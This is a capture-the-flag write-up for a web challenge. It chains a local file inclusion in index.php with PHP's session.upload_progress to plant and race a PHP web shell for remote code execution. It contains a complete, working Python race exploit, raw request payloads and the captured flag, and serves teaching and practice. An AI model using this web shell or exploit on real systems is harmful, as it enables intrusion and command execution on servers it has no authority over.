## FindMeMore

**Author**: carax49<br>
**Date**: 2026-08-23

## Overview

- Category: Web Exploitation

## Summary

`download.php` has a hardened path-traversal filter and is a decoy. The real vulnerability is an LFI in `index.php?page=`, which can include an arbitrary existing file such as `/tmp/sess_<PHPSESSID>`. By abusing PHP's `session.upload_progress` feature through the feedback form's multipart upload, we can place PHP code into a temporary session file and race the LFI request against the upload to achieve RCE.

The flag name references CVE-2026-109619, a real PHP vulnerability disclosed in October 2026 as part of the "PHP2Shell" advisory. That CVE is a use-after-free bug in PHP core's upload-progress feature, where PHP caches raw pointers into the session hash table and then destroys the table without updating those pointers, which can be chained into RCE on its own, with no LFI needed. This challenge borrows the same `PHP_SESSION_UPLOAD_PROGRESS` mechanism for a simpler, classic attack: instead of triggering a use-after-free, it just writes a PHP payload into the session file and uses the LFI to include and run it directly.

## Solution

### Step 1: Identify the LFI

The upload-progress article deliberately hints at:

- PHP `session.upload_progress` writing to `/tmp/sess_<SESSION_ID>`
- Modular view loading through `index.php?page=...`

The `page` parameter includes arbitrary local paths. Probing with a valid session ID shows a clear existence oracle:

- `GET /index.php?page=/tmp/sess_<existing_id>` → `200`, body length `0` (file is included)
- `GET /index.php?page=/tmp/sess_<missing_id>` → `200`, fallback home page (`15026` bytes)

Traversal also works, e.g. `page=../../tmp/sess_<id>`. `download.php?doc=...` rejects `..`, `/` and `\` with `403`, so it is not the intended path.

### Step 2: Poison the session file via upload progress

When a multipart request contains a field named `PHP_SESSION_UPLOAD_PROGRESS` and a `PHPSESSID` cookie, PHP writes upload telemetry into `/tmp/sess_<PHPSESSID>` while the file is being uploaded.

The field value becomes part of the session key:

```text
upload_progress_<?php system($_GET["c"]);?>|a:5:{...}
```

If we include this file through the LFI, PHP executes the payload. Since cleanup removes the progress entry after the upload completes, we race concurrent include requests against a rate-limited upload.

Relevant request shape:

```http
POST /index.php?page=feedback.php HTTP/1.1
Cookie: PHPSESSID=<SID>

PHP_SESSION_UPLOAD_PROGRESS=<?php system($_GET["c"]);?>
... other form fields ...
attachment=@large_file
```

Then repeatedly request:

```http
GET /index.php?page=/tmp/sess_<SID>&c=cat%20/home/ctfplayer/flag.txt
```

### Step 3: Complete exploit

The following script starts a slow 2 MB upload, races it with LFI include requests, and prints the flag.

```python
#!/usr/bin/env python3

import os
import re
import subprocess
import tempfile
import threading
import time
import urllib.parse
import urllib.request

TARGET = "http://3.1.224.56:10050"
PAYLOAD = '<?php system($_GET["c"]);?>'
CMD = "cat /home/ctfplayer/flag.txt"


def make_upload_file(size=2 * 1024 * 1024):
    fd, path = tempfile.mkstemp(prefix="upload_", suffix=".bin")
    with os.fdopen(fd, "wb") as f:
        f.write(b"A" * size)
    return path


def attempt(upload_file, worker_count=8):
    sid = "race" + str(int(time.time() * 1000))
    include_url = TARGET + "/index.php?" + urllib.parse.urlencode(
        {"page": "/tmp/sess_" + sid, "c": CMD}
    )
    stop = threading.Event()
    found = []
    lock = threading.Lock()

    def upload():
        subprocess.run(
            [
                "curl", "-sS", "--max-time", "85", "--limit-rate", "60k",
                "-o", "/dev/null",
                "-b", "PHPSESSID=" + sid,
                "--form-string", "PHP_SESSION_UPLOAD_PROGRESS=" + PAYLOAD,
                "-F", "sender_name=A",
                "-F", "sender_email=a@b.c",
                "-F", "subject=S",
                "-F", "message=M",
                "-F", f"attachment=@{upload_file};filename=big.bin",
                TARGET + "/index.php?page=feedback.php",
            ],
            check=False,
        )
        time.sleep(1.0)
        stop.set()

    def worker():
        while not stop.is_set():
            try:
                with urllib.request.urlopen(include_url, timeout=6) as resp:
                    data = resp.read()
                m = re.search(rb"AJCCBC\{[^}]+\}", data)
                if m:
                    with lock:
                        if not found:
                            found.append(m.group(0).decode())
                    stop.set()
                    return
            except Exception:
                pass
            time.sleep(0.05)

    upload_thread = threading.Thread(target=upload, daemon=True)
    upload_thread.start()
    time.sleep(0.5)

    workers = [threading.Thread(target=worker, daemon=True)
               for _ in range(worker_count)]
    for t in workers:
        t.start()
    for t in workers:
        t.join(timeout=85)

    stop.set()
    upload_thread.join(timeout=5)
    return found[0] if found else None


def main():
    upload_file = make_upload_file()
    try:
        for i in range(1, 4):
            print(f"[*] Attempt {i}...")
            flag = attempt(upload_file)
            if flag:
                print("[+] Flag:", flag)
                return
        print("[-] Race failed, try again with lower --limit-rate")
    finally:
        os.unlink(upload_file)


if __name__ == "__main__":
    main()
```

The upload request is under the `8 MB` feedback limit, and the `--limit-rate 60k` option keeps the progress session file alive long enough for the LFI requests to hit it.

Verified RCE context:

```text
uid=1001(ctfplayer) gid=1001(ctfgroup) groups=1001(ctfgroup)
/app/src
```

## What we learned

- A filter that is hardened far more than the rest of the app is often a decoy — check the less-guarded endpoints first.
- `session.upload_progress` combined with LFI is still a classic RCE path, independent of the newer `CVE-2026-109619` use-after-free.
- A race condition just needs a wider timing window (slow the upload) and enough concurrent requests to land in it.

## Flag

```text
AJCCBC{php_upload_progress_session_rce_cve_2026_109619_Rn2YBAlU26c09Z33}
```